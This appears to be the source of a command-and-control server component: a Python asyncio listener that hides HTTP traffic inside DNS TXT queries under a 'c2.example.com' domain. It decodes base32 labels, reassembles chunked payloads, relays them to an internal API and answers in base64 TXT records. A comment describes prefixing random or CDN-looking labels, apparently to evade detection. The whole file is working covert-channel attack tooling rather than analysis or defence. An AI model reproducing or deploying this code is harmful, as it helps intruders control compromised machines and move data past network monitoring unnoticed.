import asyncio
import base64
import struct
import httpx

DNS_PORT = 5353
_http = None
_dns_chunks = {}


def _b32_decode(data: str) -> bytes:
    data = data.upper()
    pad = (8 - len(data) % 8) % 8
    return base64.b32decode(data + "=" * pad)


def _parse_dns_query(pkt: bytes) -> tuple[int, str, int]:
    if len(pkt) < 12:
        raise ValueError("too short")
    txid = struct.unpack("!H", pkt[:2])[0]
    qdcount = struct.unpack("!H", pkt[4:6])[0]
    pos = 12
    labels = []
    while pos < len(pkt) and pkt[pos] != 0:
        llen = pkt[pos]
        pos += 1
        labels.append(pkt[pos : pos + llen].decode("ascii", errors="replace"))
        pos += llen
    pos += 1  # null terminator
    qtype = struct.unpack("!H", pkt[pos : pos + 2])[0] if pos + 2 <= len(pkt) else 0
    qname = ".".join(labels)
    return txid, qname, qtype


def _build_txt_response(txid: int, qname: str, txt_data: bytes) -> bytes:
    hdr = struct.pack("!HHHHHH", txid, 0x8180, 1, 1, 0, 0)

    qname_wire = b""
    for label in qname.split("."):
        qname_wire += bytes([len(label)]) + label.encode("ascii")
    qname_wire += b"\x00"

    question = qname_wire + struct.pack("!HH", 16, 1)

    rdata = b""
    for i in range(0, len(txt_data), 255):
        chunk = txt_data[i : i + 255]
        rdata += bytes([len(chunk)]) + chunk

    answer = (
        struct.pack("!H", 0xC00C)
        + struct.pack("!HH", 16, 1)
        + struct.pack("!I", 0)
        + struct.pack("!H", len(rdata))
        + rdata
    )

    return hdr + question + answer


def _split_payload(payload: bytes) -> tuple[str, bytes, bytes]:
    nl = payload.find(b"\n")
    if nl < 0:
        path = payload.decode("utf-8", errors="replace") or "/"
        rest = b""
    else:
        path = payload[:nl].decode("utf-8", errors="replace") or "/"
        rest = payload[nl + 1:]
    if rest.startswith(b"\n"):
        return path, b"", rest[1:]
    sep = rest.find(b"\n\n")
    if sep >= 0:
        return path, rest[:sep], rest[sep + 2:]
    nl2 = rest.find(b"\n")
    if nl2 >= 0:
        return path, rest[:nl2], rest[nl2 + 1:]
    if rest.endswith(b"\r"):
        return path, rest, b""
    return path, b"", rest


class DnsProtocol(asyncio.DatagramProtocol):
    def __init__(self, domain_suffix: str, http_port: int = 8443):
        self.domain = domain_suffix.lower().rstrip(".")
        self.http_port = http_port
        self.transport = None

    def connection_made(self, transport):
        self.transport = transport

    def datagram_received(self, data: bytes, addr):
        asyncio.ensure_future(self._handle(data, addr))

    async def _handle(self, data: bytes, addr):
        global _http
        try:
            txid, qname, qtype = _parse_dns_query(data)
        except Exception:
            return

        if qtype != 16:  # TXT only
            return

        lower = qname.lower()
        if not lower.endswith("." + self.domain):
            return

        prefix = lower[: -(len(self.domain) + 1)]
        labels = [x for x in prefix.split(".") if x]

        # A build can put a random or CDN-looking label in front of the payload.
        # Try the whole prefix first, then drop leading labels until one decodes
        # to something that starts with a path.
        payload = None
        for start in range(len(labels)):
            candidate = "".join(labels[start:])
            if not candidate:
                continue
            try:
                decoded = _b32_decode(candidate)
            except Exception:
                continue
            if decoded[:1] == b"/":
                payload = decoded
                break
        if payload is None:
            return

        path, hdrs_bytes, body = _split_payload(payload)

        if path.startswith("/api/__dns_chunk/"):
            base_path = path.split("?", 1)[0]
            parts = base_path.strip("/").split("/")
            if len(parts) != 5:
                return
            try:
                token = parts[2]
                seq = int(parts[3])
                total = int(parts[4])
            except Exception:
                return
            if total < 1 or total > 100000 or seq < 0 or seq >= total:
                return
            rec = _dns_chunks.get(token)
            if rec is None:
                rec = {"total": total, "chunks": {}}
                _dns_chunks[token] = rec
            if rec["total"] != total:
                return
            rec["chunks"][seq] = body
            if len(rec["chunks"]) < total:
                ack = base64.b64encode(b'{"ok":true}')
                if self.transport:
                    self.transport.sendto(_build_txt_response(txid, qname, ack), addr)
                return
            full = b"".join(rec["chunks"].get(i, b"") for i in range(total))
            _dns_chunks.pop(token, None)
            path, hdrs_bytes, body = _split_payload(full)

        headers = {}
        headers.setdefault("X-Via", "dns")
        for raw_line in hdrs_bytes.split(b"\n"):
            line = raw_line.rstrip(b"\r").decode("utf-8", errors="replace")
            if ":" in line:
                k, v = line.split(":", 1)
                headers[k.strip()] = v.strip()

        if _http is None:
            from .http_utils import internal_client
            _http = internal_client()

        try:
            if body:
                resp = await _http.post(path, content=body, headers=headers)
            else:
                resp = await _http.get(path, headers=headers)
            resp_data = resp.content
        except Exception:
            resp_data = b""

        txt_payload = base64.b64encode(resp_data)
        reply = _build_txt_response(txid, qname, txt_payload)

        if self.transport:
            self.transport.sendto(reply, addr)


async def start_dns_listener(port: int = DNS_PORT, domain: str = "c2.example.com",
                              http_port: int = 8443):
    loop = asyncio.get_event_loop()
    transport, _ = await loop.create_datagram_endpoint(
        lambda: DnsProtocol(domain, http_port),
        local_addr=("0.0.0.0", port),
    )
    print(f"[+] DNS transport listener on :{port} (domain: {domain})")
    try:
        await asyncio.Event().wait()
    finally:
        transport.close()
